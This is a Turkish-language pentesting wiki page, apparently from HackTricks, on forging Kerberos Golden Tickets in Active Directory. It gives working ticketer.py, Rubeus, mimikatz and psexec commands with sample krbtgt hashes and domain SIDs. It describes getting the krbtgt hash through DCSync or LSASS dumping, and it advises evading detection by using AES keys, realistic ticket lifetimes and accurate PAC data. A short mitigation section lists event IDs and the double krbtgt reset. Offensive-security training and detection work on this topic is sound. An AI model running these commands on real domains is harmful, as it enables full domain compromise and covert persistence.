# <span class="translation-source-anchor" id="golden-ticket"></span>Altın Bilet

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>Altın bilet

**Altın Bilet** saldırısı, **herhangi bir kullanıcıyı taklit eden meşru bir Bilet Verme Bileti (TGT) oluşturmayı** , **Active Directory (AD) krbtgt hesabının NTLM karmasını** kullanarak içerir. Bu teknik özellikle avantajlıdır; çünkü etki alanındaki **herhangi bir hizmete veya makineye** taklit edilen kullanıcı olarak erişim sağlar. **krbtgt hesabının kimlik bilgilerinin hiçbir zaman otomatik olarak güncellenmediğini** unutmamak çok önemlidir.<sup>[[1]](#references)</sup>

krbtgt hesabının **NTLM karmasını edinmek** için çeşitli yöntemler kullanılabilir. Bu karma, etki alanındaki herhangi bir Etki Alanı Denetleyicisi (DC) üzerinde bulunan **Yerel Güvenlik Yetkilisi Alt Sistem Hizmeti (LSASS) işleminden** veya **NT Dizin Hizmetleri (NTDS.dit) dosyasından** çıkarılabilir. Ayrıca, bu NTLM karmasını elde etmenin bir başka yolu da **DCsync saldırısı gerçekleştirmektir** . Bu işlem, Mimikatz'daki **lsadump::dcsync modülü** veya Impacket'in **secretsdump.py betiği** gibi araçlarla yapılabilir. Bu işlemleri gerçekleştirmek için genellikle **etki alanı yöneticisi ayrıcalıkları veya benzer düzeyde erişim gerektiğini** vurgulamak önemlidir.<sup>[[2]](#references)</sup>

NTLM karması bu amaç için geçerli bir yöntem olsa da operasyonel güvenlik gerekçeleriyle **Gelişmiş Şifreleme Standardı (AES) Kerberos anahtarlarını (AES128 ve AES256) kullanarak bilet oluşturmanız** **şiddetle tavsiye edilir** . Modern etki alanlarında bu daha da önemlidir; çünkü **RC4 kullanımı aşamalı olarak sonlandırılmaktadır** ve Kerberos telemetrisinde çok daha belirgin hâle gelmektedir.<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>Modern bilet oluşturma notları

Mümkün olduğunda, önce **LDAP ve SYSVOL'u sorgulayın** ; ardından değerleri elle uydurmak yerine gerçek etki alanı ilkesini ve kullanıcı PAC değerlerini kullanarak bileti oluşturun:<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap`, daha gerçekçi bir PAC oluşturmak için kullanılan kullanıcı, grup, NetBIOS ve ilke verilerini DC'den ister.
- `/printcmd`, alınan PAC alanlarını içeren çevrimdışı bir komut satırı yazdırır; bu, daha sonra LDAP'a yeniden başvurmadan aynı bileti oluşturmak istediğinizde kullanışlıdır.
- `/extendedupndns`, `samAccountName` ve hesap SID'sini içeren daha yeni `UpnDns` PAC öğelerini ekler.
- `/oldpac`, daha yeni `Requestor` ve `Attributes` PAC arabelleklerini kaldırır; bu seçenek varsayılan uygulamalar için değil, daha çok eski ortamlardaki uyumluluğu test etmek için kullanışlıdır.

Linux'ta, Impacket'in yeni sürümleri daha yeni PAC yapılarını eklemeyi ve gerçekçi bir geçerlilik süresi belirlemeyi de destekler:

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` değeri **saat** cinsindendir. Varsayılan değer, göze çarpan **10 yıldır**.
- `-extra-pac`, daha yeni `UPN_DNS` PAC bilgilerini ekler.
- `-old-pac`, eski PAC düzenini zorlar.
- `-extra-sid`, PAC'nin ek SID'lere ihtiyaç duyduğu durumlarda kullanışlıdır (örneğin, [SID Geçmişi Enjeksiyonu](sid-history-injection.md) bölümünde ele alınan alt etki alanından üst etki alanına ayrıcalık yükseltme senaryolarında).

**Altın** **bilet enjekte edildikten** sonra paylaşılan dosyalara **(C$)** erişebilir, hizmetleri ve WMI'ı çalıştırabilirsiniz. Böylece bir kabuk elde etmek için **psexec** veya **wmiexec** kullanabilirsiniz (winrm üzerinden kabuk elde edilemediği anlaşılıyor).

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>Yaygın tespitleri atlatma

Altın biletleri tespit etmenin en yaygın yolları, ağ trafiğindeki **Kerberos trafiğini incelemektir** . Mimikatz varsayılan olarak TGT'yi **10 yıl geçerli olacak şekilde imzalar**; bu, bu TGT ile yapılan sonraki TGS isteklerinde anormal bir durum olarak öne çıkar.

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

Başlangıç ofsetini, süreyi ve en fazla yenileme sayısını (tümü dakika cinsinden) kontrol etmek için `/startoffset`, `/endin` ve `/renewmax` parametrelerini kullanın.

```
Get-DomainPolicy | select -expand KerberosPolicy
```

Ne yazık ki TGT'nin ömrü 4769 olaylarında kaydedilmez; bu nedenle bu bilgiyi Windows olay günlüklerinde bulamazsınız. Ancak ilişkilendirebileceğiniz şey, **öncesinde 4768 olmadan 4769'ların görülmesidir**. **TGT olmadan TGS istemek mümkün değildir** ve bir TGT'nin verildiğine dair kayıt yoksa bunun çevrimdışı olarak sahte oluşturulduğu sonucuna varabiliriz.

**Daha yeni Windows sürümlerinde**, Olay Kimlikleri **4768** ve **4769** çok daha iyi **şifreleme türü telemetrisi** de sunar. `krbtgt`, istemciler ve hizmet hesaplarının zaten AES anahtarlarına sahip olduğu bir etki alanında **RC4 (`0x17`** kullanan sahte bir TGT/TGS'yi tespit etmek, birkaç yıl öncesine kıyasla çok daha kolaydır. Bu, **AES destekli Altın Biletleri** tercih etmek ve etki alanının normal Kerberos ilkesine olabildiğince yakın kalmak için bir başka nedendir.

Bir diğer OPSEC sorunu da **PAC doğruluğudur**. Gerçekçi olmayan grup üyelikleri, yeni PAC arabelleklerinin eksikliği veya LDAP'taki hesap meta verileriyle uyuşmayan hesap bilgileri içeren biletlerin tespit edilmesi, savunma ekipleri PAC içeriğini AD verileriyle doğruladığında daha kolaydır. Bir etki alanı denetleyicisi tarafından gerçekten verilmiş gibi görünen bir TGT'ye ihtiyacınız varsa şunları inceleyin:

{{#ref}}
diamond-ticket.md
{{#endref}}

Ayrıca kalıcılığın **ortama bağlı sınırları** vardır. `krbtgt` hesabı **2 parolalık bir geçmiş** tutar; dolayısıyla sahte bir TGT, önceki anahtarla imzalanmışsa **ilk** `krbtgt` sıfırlamasından sonra da geçerli kalabilir. Savunma ekiplerinin Altın Biletleri geçersiz kılmak için **`krbtgt`'yi iki kez sıfırlamasının** ve sıfırlamalar arasında etki alanının en uzun bilet ömrü kadar beklemesinin nedeni budur.<sup>[[3]](#references)</sup>

**Bu tespit kontrolünü atlatmak** için diamond biletleri inceleyin.

### <span class="translation-source-anchor" id="mitigation"></span>Azaltma

- 4624: Hesap oturumu açma
- 4672: Yönetici oturumu açma
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

Savunma ekiplerinin uygulayabileceği diğer küçük yöntemler arasında, varsayılan etki alanı yöneticisi hesabı gibi hassas kullanıcılar için 4769 olaylarında **uyarı vermek** ve normalde AES biletleri veren etki alanlarında `krbtgt` için **RC4 kullanımında uyarı vermek** yer alır.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Kerberos (II): Kerberos'a nasıl saldırılır?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos: Altın Biletler](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD Ormanını Kurtarma - krbtgt parolasını sıfırlama | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – Hizmet hesabı bileti verilmesinde Kerberos KDC'nin RC4 kullanımını yönetme (CVE-2026-20833)](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
